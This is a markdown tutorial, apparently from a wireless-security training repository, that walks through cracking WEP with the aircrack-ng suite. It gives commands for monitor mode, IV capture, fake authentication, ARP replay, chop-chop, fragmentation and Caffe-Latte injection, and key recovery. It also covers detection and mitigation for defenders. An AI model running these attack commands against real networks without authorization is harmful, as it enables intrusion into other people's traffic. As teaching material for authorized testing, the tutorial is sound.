# WEP Cracking

Part of the [WEP Cracking Techniques](Readme.md) module — the end-to-end workflow for recovering a WEP key by collecting initialization vectors (IVs) and running statistical attacks with the aircrack-ng suite.

> **Warning:** WEP cracking captures and decrypts traffic on a wireless network. Only perform these attacks against networks you own or are explicitly authorized to test. Unauthorized access is illegal in most jurisdictions.

## Overview

WEP (Wired Equivalent Privacy) is a legacy Wi-Fi security protocol designed to provide confidentiality similar to wired networks. It is now deprecated and insecure due to multiple cryptographic weaknesses.

### Key Characteristics

- Uses RC4 stream cipher  

- Employs 24-bit Initialization Vector (IV)  

- IV is transmitted in plaintext  

- Vulnerable to IV reuse and statistical attacks  

---

## Why WEP is Insecure

1. Small IV Size (24-bit)  

   - IV space ≈ 16 million values  

   - Repeats quickly in busy networks  

2. Weak Key Scheduling (RC4)  

   - Vulnerable to attacks like:  

	 - FMS (Fluhrer, Mantin, Shamir)  

	 - KoreK  

	 - PTW (Pyshkin, Tews, Weinmann)  

3. No Proper Integrity Protection  

   - Uses CRC-32 (not cryptographically secure)  

4. No Replay Protection  

   - Allows packet replay attacks  

---

## Requirements for WEP Cracking

- Wireless card supporting monitor mode and packet injection  

- Tools:  

  - aircrack-ng  
  
  - airodump-ng  
  
  - aireplay-ng  

---

## Step 1: Enable Monitor Mode

```bash
airmon-ng start wlan0
```

> Example output interface:

```text
wlan0mon
```

---

## Step 2: Discover Target Network

```bash
airodump-ng wlan0mon
```

- Identify:

	- BSSID (AP MAC)

	- Channel

	- ESSID


---

## Step 3: Capture Packets (IV Collection)

```bash
airodump-ng --channel [channel] --bssid [BSSID] --write wep_capture wlan0mon
```

> Example:

```bash
airodump-ng --channel 1 --bssid 50:D4:F7:47:82:46 --write /tmp/wep wlan0mon
```

> Monitor:

- `#Data` column indicates IV count


---

## Step 4: Accelerate IV Collection (Packet Injection)

### 4.1 Fake Authentication

```bash
aireplay-ng --fakeauth 0 -a [AP_MAC] -h [YOUR_MAC] wlan0mon
```

> Example:

```bash
aireplay-ng --fakeauth 0 -a 50:D4:F7:47:82:46 -h 58:A0:23:DD:A3:10 wlan0mon
```

---

### 4.2 ARP Replay Attack (Most Effective)

```bash
aireplay-ng --arpreplay -b [AP_MAC] -h [YOUR_MAC] wlan0mon
```

- Captures an ARP request

- Reinjects it repeatedly

- Forces AP to generate new packets with new IVs


---

### 4.3 Interactive Packet Replay

```bash
aireplay-ng --interactive -b [AP_MAC] -h [YOUR_MAC] wlan0mon
```

- Allows manual packet selection and replay


---

### 4.4 Chop-Chop Attack

```bash
aireplay-ng --chopchop -b [AP_MAC] -h [YOUR_MAC] wlan0mon
```

- Decrypts a single packet byte-by-byte

- Recovers keystream


---

### 4.5 Fragmentation Attack

```bash
aireplay-ng --fragment -b [AP_MAC] -h [YOUR_MAC] wlan0mon
```

- Obtains keystream by fragmenting packets

- Often faster than Chop-Chop


---

### 4.6 Cafe-Latte Attack (Client-Based)

```bash
aireplay-ng --caffe-latte -b [AP_MAC] -h [YOUR_MAC] wlan0mon
```

- Targets wireless clients instead of AP

- Works even if AP is not reachable


---

## Step 5: Crack the WEP Key

```bash
aircrack-ng wep_capture-01.cap
```

### Required IVs (Approximate)

|Key Type|IVs Needed|
|---|---|
|64-bit|~20,000 – 50,000|
|128-bit|~100,000 – 500,000|

---

## Tips for Faster Cracking

- Use ARP replay whenever possible

- Ensure strong signal strength

- Use multiple injection attacks simultaneously

- Target busy networks

- Monitor IV growth in real-time


---

## Common Issues and Fixes

### Injection Not Working

- Check driver compatibility

- Run:


```bash
aireplay-ng --test wlan0mon
```

### Authentication Failed

- Retry fake authentication

- Reduce distance to AP


### Low IV Rate

- Switch to ARP replay or fragmentation attack


---

## Attack Comparison

|Attack Type|Speed|Requirement|Use Case|
|---|---|---|---|
|ARP Replay|High|ARP packet|Best overall|
|Fragmentation|High|Some traffic|Good alternative|
|Chop-Chop|Medium|Packet capture|Slower, educational|
|Cafe-Latte|High|Client presence|No AP required|

---

## Security Considerations

### Detection (Blue Team)

WEP attacks are noisy and detectable by a monitoring team:

- **Injection floods** — ARP-request replay produces a sudden, sustained spike of near-identical short frames from a single station. A [WIDS](../Enterprise-Wireless-Security-and-Reporting/Wireless-Intrusion-Detection-Systems.md) flags the abnormal frame rate.
- **Fake authentication** — repeated association/authentication from an unassociated MAC is anomalous and logged by managed APs.
- **Deauthentication storms** — attackers often deauth clients to harvest ARP packets; bursts of deauth frames are a classic WIDS signature.

> **Note:** Because WEP itself is broken, the only reliable "detection" is noticing the attack in progress. Retiring WEP eliminates the exposure entirely.

### Mitigation

- Disable WEP completely — it cannot be made safe.
- Use WPA2 (AES-CCMP) or, preferably, WPA3.
- Enforce strong, rotated passphrases and enable AP-side client monitoring.
- Deploy a wireless IDS to alert on injection and deauthentication activity.

---

## References

- [Aircrack-ng — Simple WEP Crack](https://www.aircrack-ng.org/doku.php?id=simple_wep_crack)
- [Aircrack-ng — aircrack-ng documentation](https://www.aircrack-ng.org/doku.php?id=aircrack-ng)
- [Tews & Beck — Breaking 104-bit WEP in Under a Minute (PTW)](https://eprint.iacr.org/2007/120.pdf)
- [Fluhrer, Mantin & Shamir — Weaknesses in the Key Scheduling Algorithm of RC4 (FMS)](https://www.cs.cornell.edu/people/egs/615/rc4_ksaproc.pdf)
- [Cisco Wireless WLAN Keygen reference](https://www.firewall.cx/cisco-technical-knowledgebase/cisco-wireless/828-cisco-wireless-wlan-keygen.html)

---

## Summary

- WEP cracking relies on:

	- Collecting large numbers of IVs

	- Exploiting IV reuse

	- Applying statistical attacks


With tools like aircrack-ng, WEP keys can be recovered quickly, making WEP unsuitable for secure communication.

## Related
- [WEP Cracking Techniques](Readme.md) — module index
- [Aircrack-ng](Aircrack-ng.md) — recovers WEP keys from IVs
- [Aireplay-ng](Aireplay-ng.md) — injection and replay to generate IVs
- [Initialization-Vectors-and-IV-Collection](Initialization-Vectors-and-IV-Collection.md) — gathering IVs at scale
- [WiFi-Encryption-Protocols](../Wireless-Encryption-and-Authentication/WiFi-Encryption-Protocols.md) — explains WEP weaknesses
- [WPA-and-WPA2-Cracking](../WPA-WPA2-Cracking/WPA-and-WPA2-Cracking.md) — successor protocol attacks
- [Deauthentication-Attacks](../Wireless-Denial-of-Service-Attacks/Deauthentication-Attacks.md) — speeds IV collection via replay
- [Wireless-Network-Interface-Cards(WNICs)](../Wireless-Network-Cards-and-Adapters/Wireless-Network-Interface-Cards(WNICs).md) — monitor mode for capture
